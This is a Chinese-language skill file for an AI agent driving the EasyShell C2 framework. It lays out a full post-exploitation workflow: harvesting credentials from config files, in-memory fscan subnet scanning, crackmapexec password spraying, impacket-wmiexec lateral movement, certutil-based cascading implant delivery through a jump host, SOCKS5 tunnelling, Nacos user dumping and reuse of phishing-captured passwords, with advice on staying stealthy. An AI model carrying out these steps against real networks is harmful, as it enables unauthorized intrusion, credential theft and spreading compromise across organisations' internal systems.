---
name: easyshell-lateral
description: >-
  EasyShell C2 驱动内网渗透：端口/进程→敏感配置→pass.txt→inline-bin fscan→密码喷洒/横向。
  SOCKS5 隧道避坑 / 直连优先 / Nacos 凭据收割。用户做内网横向、信息收集时使用。
---

# easyshell-lateral: 内网渗透标准作业流程

> **使用边界（先读）**：EasyShell / WebShell MCP 是**后渗透 C2 管理通道**，不是 ssh / nc / telnet / curl / 浏览器 / 端口扫描器，也不是“测试目标能否连上”的连接器。
> 只有已取得真实控制权（命令执行 / 主机权限 / 应用或数据库权限，或已连接成功的真实 WebShell）且确需后渗透时才调用；开局侦察、Web/API 请求、PWN 远端交互、常规连接先用原生工具（http_send / curl / exec / pwntools 等）。
> 会话类工具必须使用 `easyshell_list_clients` 返回的真实在线 UID / `webshell_connect` 返回的 `session_id`；不编造 UID、不反复上线/建监听；经典单点题拿到 Flag 或判题成功即停止后渗透动作。

> **核心逻辑:** 进内网第一步看端口 → 找进程 → 搜配置 → 取密码 → 扫网段 → 喷密码
>
> **两条路线:**
> 1. 植入体本地 `inline-bin` 跑 fscan（`-np` 无 ping，相对隐蔽）
> 2. TeamServer 建 SOCKS5，本机 proxychains / curl 透传扫描

---

## 零、EasyShell C2 操作要点

### Shell vs 内存执行

**选型顺序：插件 > 文件 API > 命令。** 能从 `easyshell_list_plugins` 里找到现成插件（尤其 inline-bin 的
fscan 之类），就别用 exec_cmd 拼一长串命令 —— 内存执行不落盘、少起进程，流量与进程噪声都小得多。

| 方式 | 适用 | 特点 |
|------|------|------|
| `easyshell_memory_exec` / `easyshell_execute_plugin` | fscan、Rubeus、BOF、信息收集类 | **首选**：无落盘或最小落盘，噪声最小 |
| `easyshell_read_file` | 读 txt/json 结果 | 走植入体协议，无 cmd |
| `easyshell_exec_cmd` | whoami、netstat、短命令（且插件覆盖不到时） | 轮询 shell 缓冲区，多开 cmd.exe |

降噪：命令能合并就合并（`cmd /c "a&b"`）；不在植入体上跑全段高并发扫描/爆破，
先建 SOCKS5 在本机慢速扫（`tunneling-and-pivoting` 同理）；不反复重传同一个文件。

### 路径写法

```python
# ✅ Windows 正斜杠
path = 'C:/Users/Administrator/result.txt'
# ❌ 反斜杠在 Python 字符串里易转义
```

### 快速 Python（MCP 环境）

```bash
python -c "import asyncio; from easyshell_api import client_from_env; ..."
```

---

## 一、Phase 1: 端口 → 进程

```python
easyshell_exec_cmd(uid, 'cmd /c "netstat -ano | findstr LISTENING&tasklist"')
```

解读：3306→MySQL、80/8080→Web、3389→RDP、8848→Nacos。

---

## 二、Phase 2: 敏感信息采集

```python
# searchall64 若已在 Extensions/tools/
easyshell_memory_exec(uid, "easyshell_plugins/tools/searchall64.exe", "inline-bin", 'search -p C:\\')

# 或 shell 定向读（合并一条）
easyshell_exec_cmd(uid, 'cmd /c "type C:\\phpstudy_pro\\Extensions\\MySQL*\\my.ini 2>nul&dir /s /b C:\\*.env 2>nul"')
```

---

## 三、Phase 3: pass.txt 密码本

从 searchall / 配置文件输出提取：

```python
PASSWORD_PATTERNS = [
    r'(?i)(password|passwd|pwd)\s*[=:]\s*["\']?([^"\'\s;]+)',
    r'(?i)(secret|api_key|token)\s*[=:]\s*["\']?([^"\'\s;]+)',
    r'jdbc:mysql://[^"\'\s]+',
]
```

追加弱口令：`admin123`, `P@ssw0rd`, `root@123` 等。

---

## 四、Phase 4: fscan -np 资产扫描

### 方案 A：inline-bin（推荐）

```python
easyshell_exec_cmd(uid, "ipconfig")
# 假设网段 192.168.80.0/24

easyshell_memory_exec(
    uid,
    "easyshell_plugins/tools/fscan.exe",
    "inline-bin",
    "-h 192.168.80.0/24 -np -o C:/scan_80.txt",
)
# sleep 12s
easyshell_read_file(uid, "C:/scan_80.txt")
```

### 方案 B：SOCKS5 + 本机扫

```python
easyshell_start_socks5(uid, port=1080, force=True)
# proxychains nmap / fscan / curl
easyshell_stop_socks5(uid, 1080)
```

---

## 五、Phase 5: 密码喷洒 + 横向

```bash
proxychains crackmapexec smb 192.168.80.0/24 -u users.txt -p pass.txt
proxychains impacket-wmiexec 'admin:pass@192.168.80.148'
```

### 5.1 给「连不到 TeamServer」的内网机上线（级联投递，2026-12-13 定稿）

拿到命令执行（webshell / RCE / wmiexec 回显）但目标只能到跳板机时，
**不要** 取一键上线命令、**不要** 用 Web 投递 —— 那两条路的 URL 都指向 TeamServer，内网拉不到。
一条调用就够：

```python
# 0) 可选：先看这台跳板机的网卡/端口候选（别凭记忆填 IP）
easyshell_cascade_options(parent_uid="<跳板机uid>")

# 1) 只读预检：父机/网卡/监听器/桥地址预览 + 不要做的事
easyshell_cascade_plan(parent_uid="<跳板机uid>", child_host="192.168.80.148")

# 2) 一条龙：建桥 + 开窗 + 父机反向隧道 + 生成投递命令
#    （控制台同功能：监听管理 → 行内「级联投递」按钮，见 docs/cascade-delivery.md）
easyshell_cascade_deliver(parent_uid="<跳板机uid>", relay_ip="<父机在子机网段的IP，如192.168.32.52>", os_name="windows", arch="amd64")

# 3) 把返回的命令丢到子机命令通道执行（webshell / RCE 回显 / cmd）
#    certutil -urlcache -split -f "http://<跳板机>:18080/file/w64?proxy=tcp://<跳板机>:10800" ...
# 4) 复核：新会话 ParentUid = 跳板机
easyshell_list_clients(online_only=True)
easyshell_cascade_verify(uid="<新uid>", target="127.0.0.1:445")   # 验隧道
```

多级（三层及以上）逐级重复同一段：对上一级子机再调一次 `cascade_deliver`，
桥端口被占就换端口或让它自动顺延；多网卡用 `relay_ip` 指定与子机同段的网卡。

投递不通时的备选（按顺序，别同时上）：

1. **管理共享**：`easyshell_upload_file` 传到跳板机 → 跳板机 `copy \\子机\C$\Windows\Temp\x.exe`
   + `schtasks/wmic process call create`（要管理员凭据）；
2. **隧道作业**：`easyshell_start_socks5(跳板机)` → 本机 psexec/wmiexec/scp 经代理直连子机；
3. **落地页**：跳板机若跑着 Web（IIS/XAMPP），把载荷丢进站点根，子机 `certutil` 拉；
4. 兜底 `easyshell_start_webdelivery(…, outbound_proxy=<桥地址>)` + 反向隧道把投递端口中继到跳板机。


---

## 六、隧道与 Nacos（2026 实战教训）

### SOCKS5 出口 = 植入体 IP

```
本机 → TeamServer:1080 → 植入体 → 目标
              ↑ 监听在 C2      ↑ 出口非 C2
```

- 本机 VMnet/NAT 能直连目标 → **直接打，不绕隧道**
- ping 通 ≠ TCP 通

### Nacos 8848 凭据收割

```bash
# 本机直连（优先）
easyshell_send_http("http://target:8848/nacos/v1/auth/users?pageNo=1&pageSize=10", headers="User-Agent: Nacos-Server")

# 或经隧道
easyshell_tunnel_curl(1080, "http://target:8848/nacos/v1/auth/users?pageNo=1&pageSize=10", headers="User-Agent: Nacos-Server")
```

---

## 七、复盘原则

| 场景 | 正确 | 错误 |
|------|------|------|
| 扫描 | inline-bin fscan | 反复 upload exe |
| 读结果 | file/filecontent | type 命令 |
| 多命令 | cmd /c "a&b&c" | 连发 10 条 sendcommand |
| 隧道 | 先测直连 | 以为 C2 出口万能 |
| API | MCP / easyshell_api | 裸 JSON POST |

---

## 八、输出产物

```
lateral_results/
├── 1-ports.txt
├── 2-searchall.txt
├── 4-pass.txt
├── 5-scan_80.txt
└── 6-summary.json
```

---

## 九、钓鱼凭据复用

若 [[easyshell-phishing]] 活动捕获到 username/password：

1. 写入 `4-pass.txt`，与 searchall 提取的密码合并去重
2. 优先对活动目标域/网段做喷洒（`crackmapexec` / `fscan -userf -pwdf`）
3. 喷洒成功拿到 shell 后，用 `easyshell_forward_connect` 或新监听器收线，再进 Phase 1

> 钓鱼凭据与内网配置文件密码分开存档，避免混用导致锁定账户。
